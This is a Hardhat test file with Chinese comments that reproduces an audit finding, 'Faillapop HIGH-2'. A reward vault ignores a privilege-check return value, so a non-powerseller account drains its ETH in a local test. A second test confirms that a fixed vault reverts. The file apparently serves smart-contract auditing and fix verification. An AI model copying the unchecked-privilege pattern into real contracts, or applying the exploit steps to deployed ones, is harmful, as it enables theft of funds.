const { ethers } = require("hardhat");
const assert = require("assert");

describe("Faillapop HIGH-2 PoC（claimRewards 忽略 checkPrivilege 返回值）", function () {
  it("漏洞版：非 powerseller 也能领奖励", async function () {
    const [owner, random] = await ethers.getSigners();

    const NFT = await ethers.getContractFactory("MockPowersellerNFT");
    const nft = await NFT.deploy();
    await nft.waitForDeployment();
    // 注意：random 从未被设为 powerseller

    const Vault = await ethers.getContractFactory("BuggyRewardVault");
    const vault = await Vault.deploy(await nft.getAddress());
    await vault.waitForDeployment();

    await vault.setMax(ethers.parseEther("1"));
    await owner.sendTransaction({ to: await vault.getAddress(), value: ethers.parseEther("1") });

    const isPs = await nft.powerseller(random.address);
    console.log("[漏洞版] random 是 powerseller 吗:", isPs, "(false，本应无权领取)");

    await vault.connect(random).claimRewards();

    const bal = await ethers.provider.getBalance(await vault.getAddress());
    console.log("[漏洞版] 领取后 vault 余额:", ethers.formatEther(bal), "ETH (应 0，被非特权者领走)");

    assert.strictEqual(bal.toString(), "0", "非特权者应领走奖励");
    console.log("✓ 复现成功\n");
  });

  it("修复版：非 powerseller 被拒绝", async function () {
    const [owner, random] = await ethers.getSigners();

    const NFT = await ethers.getContractFactory("MockPowersellerNFT");
    const nft = await NFT.deploy();
    await nft.waitForDeployment();

    const Vault = await ethers.getContractFactory("FixedRewardVault");
    const vault = await Vault.deploy(await nft.getAddress());
    await vault.waitForDeployment();

    await vault.setMax(ethers.parseEther("1"));
    await owner.sendTransaction({ to: await vault.getAddress(), value: ethers.parseEther("1") });

    let reverted = false;
    try {
      await vault.connect(random).claimRewards();
    } catch (e) {
      reverted = true;
    }

    assert.strictEqual(reverted, true, "修复版应回滚");
    const bal = await ethers.provider.getBalance(await vault.getAddress());
    assert.strictEqual(bal.toString(), ethers.parseEther("1").toString(), "奖励应保留");
    console.log("✓ 修复验证成功\n");
  });
});
